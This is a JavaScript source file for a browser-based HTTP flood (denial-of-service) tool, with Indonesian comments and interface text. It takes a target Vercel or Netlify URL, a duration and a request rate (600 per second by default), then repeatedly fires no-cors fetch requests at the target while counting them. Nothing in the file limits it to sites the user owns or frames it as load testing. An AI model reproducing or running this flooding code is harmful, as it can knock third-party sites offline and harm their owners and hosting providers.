let attackInterval;
let timerInterval;
let totalRequests = 0;
let secondsPassed = 0;

const startBtn = document.getElementById('startBtn');
const okBtn = document.getElementById('okBtn');
const overlay = document.getElementById('overlay');

startBtn.addEventListener('click', () => {
    const url = document.getElementById('targetUrl').value;
    const duration = parseInt(document.getElementById('duration').value);
    const rps = parseInt(document.getElementById('rps').value);

    if(!url.includes('vercel.app') && !url.includes('netlify.app')) {
        alert("Target harus domain Vercel atau Netlify!");
        return;
    }

    // Reset stats
    totalRequests = 0;
    secondsPassed = 0;
    document.getElementById('currentTarget').innerText = url;
    document.getElementById('statusText').innerText = "MENYERANG...";
    startBtn.disabled = true;

    // Logic Serangan (HTTP Flood)
    attackInterval = setInterval(() => {
        for(let i = 0; i < rps; i++) {
            fetch(url, { mode: 'no-cors' }).catch(() => {});
            totalRequests++;
        }
        document.getElementById('attackCount').innerText = totalRequests;
    }, 1000);

    // Logic Timer
    timerInterval = setInterval(() => {
        secondsPassed++;
        document.getElementById('timerCount').innerText = secondsPassed;

        if(secondsPassed >= duration) {
            stopAttack();
        }
    }, 1000);
});

function stopAttack() {
    clearInterval(attackInterval);
    clearInterval(timerInterval);
    document.getElementById('statusText').innerText = "SELESAI";
    overlay.style.display = 'flex';
}

okBtn.addEventListener('click', () => {
    // Reset semua GUI (Nilai input dan teks)
    document.getElementById('targetUrl').value = "";
    document.getElementById('duration').value = "60";
    document.getElementById('rps').value = "600";
    document.getElementById('attackCount').innerText = "0";
    document.getElementById('timerCount').innerText = "0";
    document.getElementById('currentTarget').innerText = "-";
    document.getElementById('statusText').innerText = "Idle";
    
    startBtn.disabled = false;
    overlay.style.display = 'none';
});
                                                    
